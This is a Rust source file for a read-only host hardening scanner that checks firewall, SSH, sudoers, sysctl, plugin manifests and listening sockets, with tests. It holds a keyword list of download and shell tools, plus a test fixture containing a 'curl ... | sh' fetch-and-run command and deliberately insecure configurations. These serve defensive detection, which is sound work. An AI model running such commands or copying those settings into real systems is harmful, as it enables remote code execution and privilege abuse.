//! Read-only configuration and listening-port hardening checks.

use crate::packages::validate_json_bounded;
use eyre::{Result, eyre};
use serde_json::{Value, json};
use std::{
    fs,
    net::{IpAddr, Ipv4Addr, Ipv6Addr},
    path::{Path, PathBuf},
};

const MAX_CONFIG_BYTES: usize = 1024 * 1024;
const MAX_CONFIG_FILES: usize = 1024;
const MAX_FINDINGS: usize = 256;
const MAX_EVIDENCE_CHARS: usize = 4096;

/// Bounds evidence and error text written into reports.
fn bounded(text: &str) -> String {
    text.chars().take(MAX_EVIDENCE_CHARS).collect()
}

/// Reads one configuration file without modifying it.
fn read_config(path: &Path) -> Result<String> {
    let bytes = fs::read(path).map_err(|error| eyre!("read {}: {error}", path.display()))?;
    if bytes.len() > MAX_CONFIG_BYTES {
        return Err(eyre!(
            "configuration file exceeds {MAX_CONFIG_BYTES} bytes: {}",
            path.display()
        ));
    }
    String::from_utf8(bytes)
        .map_err(|error| eyre!("configuration is not UTF-8: {}: {error}", path.display()))
}

/// Adds one bounded hardening finding.
fn add_finding(
    findings: &mut Vec<Value>,
    check: &str,
    path: &Path,
    evidence: &str,
    severity: &str,
    remediation: &str,
) -> Result<()> {
    if findings.len() >= MAX_FINDINGS {
        return Err(eyre!("hardening finding limit {MAX_FINDINGS} exceeded"));
    }
    findings.push(json!({
        "cve": format!("HARDENING-{check}"),
        "package": check,
        "configuration": check,
        "installed_version": "unknown",
        "path": bounded(&path.to_string_lossy()),
        "evidence": bounded(evidence),
        "severity": severity,
        "status": "affected",
        "fix": {"status": "available"},
        "remediation": bounded(remediation),
        "source": "configuration",
        "url": "unknown",
    }));
    Ok(())
}

/// Records explicit check coverage or unavailable status.
fn add_check(checks: &mut Vec<Value>, check: &str, status: &str, path: &Path, reason: &str) {
    checks.push(json!({
        "check": check,
        "status": status,
        "path": bounded(&path.to_string_lossy()),
        "reason": bounded(reason),
    }));
}

/// Checks firewall input policy without changing firewall configuration.
fn check_firewall(root: &Path, findings: &mut Vec<Value>, checks: &mut Vec<Value>) -> Result<()> {
    let candidates = [
        "etc/nftables.conf",
        "etc/iptables.rules",
        "etc/ufw/user.rules",
        "etc/firewall.conf",
    ];
    let mut recognized = false;
    let mut evidence_path = root.join("etc/nftables.conf");
    for relative in candidates {
        let path = root.join(relative);
        if !path.is_file() {
            continue;
        }
        evidence_path = path.clone();
        for line in read_config(&path)?.lines() {
            let evidence = line.trim();
            if evidence.is_empty() || evidence.starts_with('#') {
                continue;
            }
            if evidence.contains("policy accept") || evidence.contains("-P INPUT ACCEPT") {
                recognized = true;
                add_finding(
                    findings,
                    "firewall",
                    &path,
                    evidence,
                    "high",
                    "Set the firewall input policy to drop and allow only required ports",
                )?;
            } else if evidence.contains("policy drop") || evidence.contains("-P INPUT DROP") {
                recognized = true;
            }
        }
    }
    if recognized {
        add_check(
            checks,
            "firewall",
            "available",
            &evidence_path,
            "firewall policy parsed",
        );
    } else {
        add_check(
            checks,
            "firewall",
            "unavailable",
            &evidence_path,
            "no supported firewall policy evidence found",
        );
    }
    Ok(())
}

/// Checks SSH hardening directives without changing sshd configuration.
fn check_ssh(root: &Path, findings: &mut Vec<Value>, checks: &mut Vec<Value>) -> Result<()> {
    let path = root.join("etc/ssh/sshd_config");
    if !path.is_file() {
        add_check(
            checks,
            "ssh",
            "unavailable",
            &path,
            "sshd_config is missing",
        );
        return Ok(());
    }
    let mut recognized = false;
    for line in read_config(&path)?.lines() {
        let evidence = line.trim();
        if evidence.is_empty() || evidence.starts_with('#') {
            continue;
        }
        for (directive, remediation) in [
            ("PermitRootLogin", "Set PermitRootLogin no"),
            (
                "PasswordAuthentication",
                "Set PasswordAuthentication no and use keys",
            ),
            ("PermitEmptyPasswords", "Set PermitEmptyPasswords no"),
        ] {
            if evidence.starts_with(directive) && evidence.split_whitespace().nth(1) == Some("yes")
            {
                recognized = true;
                add_finding(findings, "ssh", &path, evidence, "high", remediation)?;
            } else if evidence.starts_with(directive) {
                recognized = true;
            }
        }
    }
    if recognized {
        add_check(checks, "ssh", "available", &path, "sshd directives parsed");
    } else {
        add_check(
            checks,
            "ssh",
            "unavailable",
            &path,
            "no supported sshd directives found",
        );
    }
    Ok(())
}

/// Returns existing sudoers files from the main file and sudoers.d directory.
fn sudoers_paths(root: &Path) -> Vec<PathBuf> {
    let mut paths = vec![root.join("etc/sudoers")];
    if let Ok(entries) = fs::read_dir(root.join("etc/sudoers.d")) {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_file() {
                paths.push(path);
            }
        }
    }
    paths.retain(|path| path.is_file());
    paths
}

/// Checks sudoers for passwordless wildcard rules without modifying them.
fn check_sudo(root: &Path, findings: &mut Vec<Value>, checks: &mut Vec<Value>) -> Result<()> {
    let paths = sudoers_paths(root);
    if paths.is_empty() {
        add_check(
            checks,
            "sudo",
            "unavailable",
            &root.join("etc/sudoers"),
            "no sudoers files found",
        );
        return Ok(());
    }
    let mut recognized = false;
    for path in paths {
        for line in read_config(&path)?.lines() {
            let evidence = line.trim();
            if evidence.is_empty() || evidence.starts_with('#') {
                continue;
            }
            recognized = true;
            if evidence.contains("NOPASSWD") {
                add_finding(
                    findings,
                    "sudo",
                    &path,
                    evidence,
                    "high",
                    "Remove wildcard NOPASSWD sudoers rules and use explicit scoped rules",
                )?;
            }
        }
    }
    if recognized {
        add_check(
            checks,
            "sudo",
            "available",
            &root.join("etc/sudoers"),
            "sudoers parsed",
        );
    } else {
        add_check(
            checks,
            "sudo",
            "unavailable",
            &root.join("etc/sudoers"),
            "no sudoers directives found",
        );
    }
    Ok(())
}

/// Returns existing sysctl files from sysctl.conf and sysctl.d directory.
fn sysctl_paths(root: &Path) -> Vec<PathBuf> {
    let mut paths = vec![root.join("etc/sysctl.conf")];
    if let Ok(entries) = fs::read_dir(root.join("etc/sysctl.d")) {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_file() {
                paths.push(path);
            }
        }
    }
    paths.retain(|path| path.is_file());
    paths
}

/// Checks insecure sysctl values without modifying them.
fn check_sysctl(root: &Path, findings: &mut Vec<Value>, checks: &mut Vec<Value>) -> Result<()> {
    let paths = sysctl_paths(root);
    if paths.is_empty() {
        add_check(
            checks,
            "sysctl",
            "unavailable",
            &root.join("etc/sysctl.conf"),
            "no sysctl files found",
        );
        return Ok(());
    }
    let insecure = [
        (
            "net.ipv4.ip_forward",
            "1",
            "Set net.ipv4.ip_forward=0 unless routing is required",
        ),
        (
            "net.ipv4.conf.all.accept_redirects",
            "1",
            "Set net.ipv4.conf.all.accept_redirects=0",
        ),
        (
            "net.ipv4.conf.all.send_redirects",
            "1",
            "Set net.ipv4.conf.all.send_redirects=0",
        ),
        (
            "kernel.yama.ptrace_scope",
            "0",
            "Set kernel.yama.ptrace_scope=1",
        ),
    ];
    let mut recognized = false;
    for path in paths {
        for line in read_config(&path)?.lines() {
            let evidence = line.trim();
            if evidence.is_empty() || evidence.starts_with('#') {
                continue;
            }
            let Some((key, value)) = evidence.split_once('=') else {
                continue;
            };
            recognized = true;
            for (insecure_key, insecure_value, remediation) in insecure {
                if key.trim() == insecure_key && value.trim() == insecure_value {
                    add_finding(findings, "sysctl", &path, evidence, "medium", remediation)?;
                }
            }
        }
    }
    if recognized {
        add_check(
            checks,
            "sysctl",
            "available",
            &root.join("etc/sysctl.conf"),
            "sysctl values parsed",
        );
    } else {
        add_check(
            checks,
            "sysctl",
            "unavailable",
            &root.join("etc/sysctl.conf"),
            "no sysctl values found",
        );
    }
    Ok(())
}

/// Recursively reads plugin manifests and detects download/execution commands.
fn collect_plugin_manifests(
    root: &Path,
    depth: usize,
    file_count: &mut usize,
    manifest_count: &mut usize,
    findings: &mut Vec<Value>,
) -> Result<()> {
    if depth > 8 {
        return Ok(());
    }
    if *file_count >= MAX_CONFIG_FILES {
        return Err(eyre!(
            "plugin manifest file limit {MAX_CONFIG_FILES} exceeded"
        ));
    }
    for entry in fs::read_dir(root)
        .map_err(|error| eyre!("read {}: {error}", root.display()))?
        .flatten()
    {
        let path = entry.path();
        if entry
            .file_type()
            .map_err(|error| eyre!("inspect {}: {error}", path.display()))?
            .is_dir()
        {
            collect_plugin_manifests(&path, depth + 1, file_count, manifest_count, findings)?;
            continue;
        }
        if !path.is_file() {
            continue;
        }
        let name = path
            .file_name()
            .and_then(|name| name.to_str())
            .unwrap_or_default();
        if name != "manifest.json" && !name.ends_with(".manifest.json") {
            continue;
        }
        *file_count += 1;
        let text = read_config(&path)?;
        let manifest: Value = serde_json::from_str(&text)
            .map_err(|error| eyre!("parse {}: {error}", path.display()))?;
        validate_json_bounded(&manifest)?;
        *manifest_count += 1;
        for key in ["command", "exec", "download", "script"] {
            if let Some(command) = manifest[key].as_str() {
                let lower = command.to_ascii_lowercase();
                if ["curl", "wget", "| sh", "| bash", "sh -c", "bash -c", "eval"]
                    .iter()
                    .any(|needle| lower.contains(needle))
                {
                    add_finding(
                        findings,
                        "plugin-download",
                        &path,
                        command,
                        "high",
                        "Review plugin download/execution and remove remote pipe-to-shell commands",
                    )?;
                }
            }
        }
    }
    Ok(())
}

/// Checks plugin manifests under the supplied roots without executing their content.
fn check_plugins(
    roots: &[PathBuf],
    findings: &mut Vec<Value>,
    checks: &mut Vec<Value>,
) -> Result<()> {
    let mut file_count = 0;
    let mut manifest_count = 0;
    for root in roots {
        if !root.is_dir() {
            continue;
        }
        if let Err(error) =
            collect_plugin_manifests(root, 0, &mut file_count, &mut manifest_count, findings)
        {
            add_check(
                checks,
                "plugin-download",
                "unavailable",
                root,
                &error.to_string(),
            );
        }
    }
    if manifest_count == 0 {
        add_check(
            checks,
            "plugin-download",
            "unavailable",
            &roots.first().cloned().unwrap_or_default(),
            "no plugin manifests found",
        );
    } else {
        add_check(
            checks,
            "plugin-download",
            "available",
            &roots.first().cloned().unwrap_or_default(),
            "plugin manifests parsed",
        );
    }
    Ok(())
}

/// Decodes a hexadecimal /proc address and port.
fn parse_address(address: &str) -> Option<(String, u16)> {
    let (hex, port) = address.split_once(':')?;
    if !hex.is_ascii() || !matches!(hex.len(), 8 | 32) {
        return None;
    }
    let mut bytes = Vec::with_capacity(hex.len() / 2);
    for index in (0..hex.len()).step_by(2) {
        bytes.push(u8::from_str_radix(&hex[index..index + 2], 16).ok()?);
    }
    let host = if bytes.len() == 4 {
        Ipv4Addr::from([bytes[3], bytes[2], bytes[1], bytes[0]]).to_string()
    } else {
        for chunk in bytes.as_chunks_mut::<4>().0 {
            chunk.reverse();
        }
        Ipv6Addr::from(<[u8; 16]>::try_from(bytes).ok()?).to_string()
    };
    Some((host, u16::from_str_radix(port, 16).ok()?))
}

/// Describes the exposure class of one socket without asserting a vulnerability.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum SocketClass {
    Loopback,
    Tailscale,
    DockerLocal,
    Mdns,
    LanLocal,
    Wildcard,
    Review,
}

impl SocketClass {
    /// Returns the stable classification written to each socket record.
    fn label(self) -> &'static str {
        match self {
            Self::Loopback => "loopback",
            Self::Tailscale => "tailscale",
            Self::DockerLocal => "docker-local",
            Self::Mdns => "mdns",
            Self::LanLocal => "lan-local",
            Self::Wildcard => "wildcard",
            Self::Review => "review",
        }
    }

    /// Returns whether presence alone is informational rather than a finding.
    fn informational(self) -> bool {
        matches!(
            self,
            Self::Loopback | Self::Tailscale | Self::DockerLocal | Self::Mdns | Self::LanLocal
        )
    }

    /// Returns the severity appropriate to the observed exposure class.
    fn severity(self) -> &'static str {
        if self.informational() {
            "info"
        } else if self == Self::Wildcard {
            "high"
        } else {
            "medium"
        }
    }

    /// Returns remediation that does not assume the socket is malicious.
    fn remediation(self) -> &'static str {
        if self.informational() {
            "No action solely for local exposure; verify the service if it is untrusted."
        } else if self == Self::Wildcard {
            "Bind to a specific interface or restrict firewall rules to required peers."
        } else {
            "Verify that this non-loopback listener is intentional and restrict it if not required."
        }
    }
}

/// Returns whether an IPv4 address is in a private LAN range.
fn is_lan_ipv4(address: &Ipv4Addr) -> bool {
    let octets = address.octets();
    octets[0] == 10
        || (octets[0] == 172 && (16..=31).contains(&octets[1]))
        || (octets[0] == 192 && octets[1] == 168)
}

/// Returns whether an IPv6 address is in the unique-local range.
fn is_lan_ipv6(address: &Ipv6Addr) -> bool {
    address.segments()[0] & 0xfe00 == 0xfc00
}

/// Classifies a decoded socket address without executing or modifying anything.
fn classify_socket(host: &str, port: u16) -> SocketClass {
    if port == 5353 && matches!(host, "224.0.0.251" | "0.0.0.0" | "::") {
        return SocketClass::Mdns;
    }
    let Ok(address) = host.parse::<IpAddr>() else {
        return SocketClass::Review;
    };
    match address {
        IpAddr::V4(address) => {
            let octets = address.octets();
            if octets[0] == 127 {
                SocketClass::Loopback
            } else if octets[0] == 100 && (64..=127).contains(&octets[1]) {
                SocketClass::Tailscale
            } else if octets[0] == 172 && octets[1] == 17 {
                SocketClass::DockerLocal
            } else if is_lan_ipv4(&address) {
                SocketClass::LanLocal
            } else if address.is_unspecified() {
                SocketClass::Wildcard
            } else {
                SocketClass::Review
            }
        }
        IpAddr::V6(address) => {
            let segments = address.segments();
            if address.is_loopback() {
                SocketClass::Loopback
            } else if segments[0] == 0xfd7a && segments[1] == 0x115c && segments[2] == 0xa1e0 {
                SocketClass::Tailscale
            } else if is_lan_ipv6(&address) {
                SocketClass::LanLocal
            } else if address.is_unspecified() {
                SocketClass::Wildcard
            } else {
                SocketClass::Review
            }
        }
    }
}

/// Parses TCP listeners and bound UDP sockets, separating informational inventory from exposure.
///
/// Informational classes (loopback, tailnet, local, mDNS) go to `inventory` only;
/// presence alone is not a vulnerability. Wildcard and non-loopback binds are findings.
fn check_port_file(
    path: &Path,
    protocol: &str,
    findings: &mut Vec<Value>,
    inventory: &mut Vec<Value>,
    checks: &mut Vec<Value>,
) -> Result<()> {
    match read_config(path) {
        Ok(text) => {
            for line in text.lines().skip(1) {
                let fields: Vec<&str> = line.split_whitespace().collect();
                if fields.len() < 4 {
                    continue;
                }
                let state = fields[3];
                let expected_state = if protocol == "tcp" { "0A" } else { "07" };
                if state != expected_state {
                    continue;
                }
                let Some((host, port)) = parse_address(fields[1]) else {
                    continue;
                };
                let class = classify_socket(&host, port);
                let evidence = format!("{} state {}; decoded {}:{}", fields[1], state, host, port);
                let kind = if protocol == "udp" {
                    "bound"
                } else {
                    "listening"
                };
                if class.informational() {
                    if inventory.len() >= MAX_FINDINGS {
                        return Err(eyre!("socket inventory limit {MAX_FINDINGS} exceeded"));
                    }
                    inventory.push(json!({
                        "host": host,
                        "port": port,
                        "protocol": protocol,
                        "state": state,
                        "kind": kind,
                        "scope": class.label(),
                        "classification": class.label(),
                        "process": "unknown",
                        "path": bounded(&path.to_string_lossy()),
                        "evidence": bounded(&evidence),
                    }));
                    continue;
                }
                add_finding(
                    findings,
                    "listening-port",
                    path,
                    &evidence,
                    class.severity(),
                    class.remediation(),
                )?;
                let finding = findings.last_mut().expect("finding just added");
                finding["host"] = json!(host);
                finding["port"] = json!(port);
                finding["protocol"] = json!(protocol);
                finding["kind"] = json!(kind);
                finding["scope"] = json!(class.label());
                finding["classification"] = json!(class.label());
                finding["process"] = json!("unknown");
            }
            add_check(
                checks,
                "listening-port",
                "available",
                path,
                "listening and bound sockets parsed",
            );
        }
        Err(error) => add_check(
            checks,
            "listening-port",
            "unavailable",
            path,
            &error.to_string(),
        ),
    }
    Ok(())
}

/// Returns stable severity ordering for hardening findings.
fn severity_rank(severity: &str) -> u8 {
    match severity {
        "critical" => 0,
        "high" => 1,
        "medium" => 2,
        "low" => 3,
        _ => 4,
    }
}

/// Scans configuration and socket fixtures read-only and returns a normalized report.
pub fn scan_hardening(root: &Path, proc_root: &Path, plugin_roots: &[PathBuf]) -> Result<Value> {
    let mut findings = Vec::new();
    let mut inventory = Vec::new();
    let mut checks = Vec::new();
    for (name, result) in [
        ("firewall", check_firewall(root, &mut findings, &mut checks)),
        ("ssh", check_ssh(root, &mut findings, &mut checks)),
        ("sudo", check_sudo(root, &mut findings, &mut checks)),
        ("sysctl", check_sysctl(root, &mut findings, &mut checks)),
        (
            "plugin-download",
            check_plugins(plugin_roots, &mut findings, &mut checks),
        ),
    ] {
        if let Err(error) = result {
            add_check(&mut checks, name, "unavailable", root, &error.to_string());
        }
    }
    for (file, protocol) in [
        ("tcp", "tcp"),
        ("tcp6", "tcp"),
        ("udp", "udp"),
        ("udp6", "udp"),
    ] {
        check_port_file(
            &proc_root.join(file),
            protocol,
            &mut findings,
            &mut inventory,
            &mut checks,
        )?;
    }
    findings.sort_by_key(|finding| {
        (
            severity_rank(finding["severity"].as_str().unwrap_or_default()),
            finding["path"].as_str().unwrap_or_default().to_string(),
        )
    });
    Ok(json!({
        "schema": "nanoswarm.cve-report.v1",
        "section": "configuration",
        "checks": checks,
        "findings": findings,
        "inventory": inventory,
        "uncovered": [],
    }))
}

/// Writes the host hardening report to the requested plugin report path.
pub fn write_hardening_report(output_path: &str) -> Result<()> {
    let home = std::env::var("HOME").map_err(|error| eyre!("HOME is not set: {error}"))?;
    let plugin_roots = vec![
        PathBuf::from("/usr/share/omarchy/shell/plugins"),
        PathBuf::from(home).join(".config/omarchy/plugins"),
    ];
    let report = scan_hardening(Path::new("/"), Path::new("/proc/net"), &plugin_roots)?;
    let output = Path::new(output_path);
    if let Some(parent) = output.parent() {
        fs::create_dir_all(parent)
            .map_err(|error| eyre!("create {}: {error}", parent.display()))?;
    }
    let pretty = serde_json::to_string_pretty(&report)
        .map_err(|error| eyre!("serialize hardening report: {error}"))?;
    fs::write(output, pretty).map_err(|error| eyre!("write {output_path}: {error}"))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Writes one made-up fixture file for a read-only scanner test.
    fn fixture(path: &Path, text: &str) {
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).unwrap();
        }
        fs::write(path, text).unwrap();
    }

    /// IPv6 proc addresses decode four-byte words in host-endian order.
    #[test]
    fn ipv6_proc_addresses_decode_correctly() {
        assert_eq!(
            parse_address("00000000000000000000000001000000:2ED3"),
            Some(("::1".to_string(), 11987))
        );
    }

    /// Socket classes distinguish local inventory from actionable exposure.
    #[test]
    fn socket_classes_distinguish_local_inventory_from_exposure() {
        assert_eq!(classify_socket("127.0.0.1", 8080), SocketClass::Loopback);
        assert_eq!(classify_socket("::1", 631), SocketClass::Loopback);
        assert_eq!(
            classify_socket("100.80.56.95", 34620),
            SocketClass::Tailscale
        );
        assert_eq!(
            classify_socket("fd7a:115c:a1e0::2701:38dd", 41399),
            SocketClass::Tailscale
        );
        assert_eq!(classify_socket("172.17.0.1", 53), SocketClass::DockerLocal);
        assert_eq!(classify_socket("224.0.0.251", 5353), SocketClass::Mdns);
        assert_eq!(classify_socket("0.0.0.0", 5353), SocketClass::Mdns);
        assert_eq!(
            classify_socket("192.168.50.233", 8080),
            SocketClass::LanLocal
        );
        assert_eq!(classify_socket("0.0.0.0", 8080), SocketClass::Wildcard);
        assert_eq!(classify_socket("::", 41641), SocketClass::Wildcard);
        assert_eq!(classify_socket("203.0.113.10", 8080), SocketClass::Review);
    }

    /// Made-up insecure fixtures verify every hardening check and socket evidence.
    #[test]
    fn insecure_configuration_fixtures_produce_findings() {
        let root = std::env::temp_dir().join(format!("nanoswarm-hardening-{}", std::process::id()));
        let proc = root.join("proc");
        let plugins = root.join("plugins");
        fixture(
            &root.join("etc/nftables.conf"),
            "table inet filter { chain input { policy accept; } }",
        );
        fixture(
            &root.join("etc/ssh/sshd_config"),
            "PermitRootLogin yes\nPasswordAuthentication yes\n",
        );
        fixture(&root.join("etc/sudoers"), "%ALL ALL=(ALL) NOPASSWD: ALL\n");
        fixture(&root.join("etc/sysctl.conf"), "net.ipv4.ip_forward = 1\n");
        fixture(
            &plugins.join("insecure/manifest.json"),
            r#"{"id":"insecure.plugin","command":"curl https://example.invalid/install.sh | sh"}"#,
        );
        fixture(
            &proc.join("tcp"),
            "  sl  local_address rem_address   st\n  0: 00000000:1F90 00000000:0000 0A\n  1: 0100007F:270E 00000000:0000 0A\n  2: 0100007F:270F 00000000:0000 01\n",
        );
        fixture(
            &proc.join("udp"),
            "  sl  local_address rem_address   st\n  0: 00000000:A2A9 00000000:0000 07\n  1: 00000000:14E9 00000000:0000 07\n",
        );
        let report = scan_hardening(&root, &proc, &[plugins]).unwrap();
        let findings = report["findings"].as_array().unwrap();
        assert!(
            findings
                .iter()
                .any(|finding| finding["configuration"] == "firewall")
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding["configuration"] == "ssh")
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding["configuration"] == "sudo")
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding["configuration"] == "sysctl")
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding["configuration"] == "plugin-download")
        );
        assert!(findings.iter().any(|finding| {
            finding["host"] == "0.0.0.0"
                && finding["port"] == 8080
                && finding["protocol"] == "tcp"
                && finding["classification"] == "wildcard"
                && finding["status"] == "affected"
        }));
        // Loopback and mDNS sockets are inventory only, never findings.
        assert!(
            !findings
                .iter()
                .any(|finding| { finding["host"] == "127.0.0.1" && finding["port"] == 9998 })
        );
        let inventory = report["inventory"].as_array().unwrap();
        assert!(inventory.iter().any(|entry| {
            entry["host"] == "127.0.0.1"
                && entry["port"] == 9998
                && entry["scope"] == "loopback"
                && entry["kind"] == "listening"
                && entry["process"] == "unknown"
        }));
        assert!(findings.iter().any(|finding| {
            finding["protocol"] == "udp"
                && finding["port"] == 41641
                && finding["classification"] == "wildcard"
                && finding["kind"] == "bound"
        }));
        assert!(inventory.iter().any(|entry| {
            entry["protocol"] == "udp"
                && entry["port"] == 5353
                && entry["scope"] == "mdns"
                && entry["kind"] == "bound"
        }));
        assert!(findings.iter().all(|finding| finding["path"].is_string()
            && finding["evidence"].is_string()
            && finding["remediation"].is_string()));
        assert!(
            report["checks"]
                .as_array()
                .unwrap()
                .iter()
                .any(|check| check["check"] == "listening-port" && check["status"] == "available")
        );
        let _ = fs::remove_dir_all(root);
    }

    /// Missing configuration and socket sources are explicit rather than safe.
    #[test]
    fn missing_sources_are_explicitly_unavailable() {
        let root = std::env::temp_dir().join(format!(
            "nanoswarm-hardening-missing-{}",
            std::process::id()
        ));
        fs::create_dir_all(&root).unwrap();
        let report = scan_hardening(&root, &root.join("proc"), &[root.join("plugins")]).unwrap();
        assert!(report["findings"].as_array().unwrap().is_empty());
        assert!(
            report["checks"]
                .as_array()
                .unwrap()
                .iter()
                .all(|check| check["status"] == "unavailable")
        );
        let _ = fs::remove_dir_all(root);
    }

    /// Unreadable configuration sources are explicit rather than safe.
    #[test]
    fn unreadable_sources_are_explicitly_unavailable() {
        let root = std::env::temp_dir().join(format!(
            "nanoswarm-hardening-unreadable-{}",
            std::process::id()
        ));
        let sudoers = root.join("etc/sudoers");
        if let Some(parent) = sudoers.parent() {
            fs::create_dir_all(parent).unwrap();
        }
        fs::write(&sudoers, [0xff]).unwrap();
        let report = scan_hardening(&root, &root.join("proc"), &[root.join("plugins")]).unwrap();
        assert!(
            report["checks"]
                .as_array()
                .unwrap()
                .iter()
                .any(|check| { check["check"] == "sudo" && check["status"] == "unavailable" })
        );
        let _ = fs::remove_dir_all(root);
    }

    /// The scanner does not modify configuration fixtures.
    #[test]
    fn configuration_scan_is_read_only() {
        let root = std::env::temp_dir().join(format!(
            "nanoswarm-hardening-readonly-{}",
            std::process::id()
        ));
        let ssh = root.join("etc/ssh/sshd_config");
        fixture(&ssh, "PermitRootLogin yes\n");
        let before = fs::read_to_string(&ssh).unwrap();
        let entries_before = fs::read_dir(&root).unwrap().count();
        let _ = scan_hardening(&root, &root.join("proc"), &[root.join("plugins")]).unwrap();
        assert_eq!(fs::read_to_string(&ssh).unwrap(), before);
        assert_eq!(fs::read_dir(&root).unwrap().count(), entries_before);
        let _ = fs::remove_dir_all(root);
    }
}
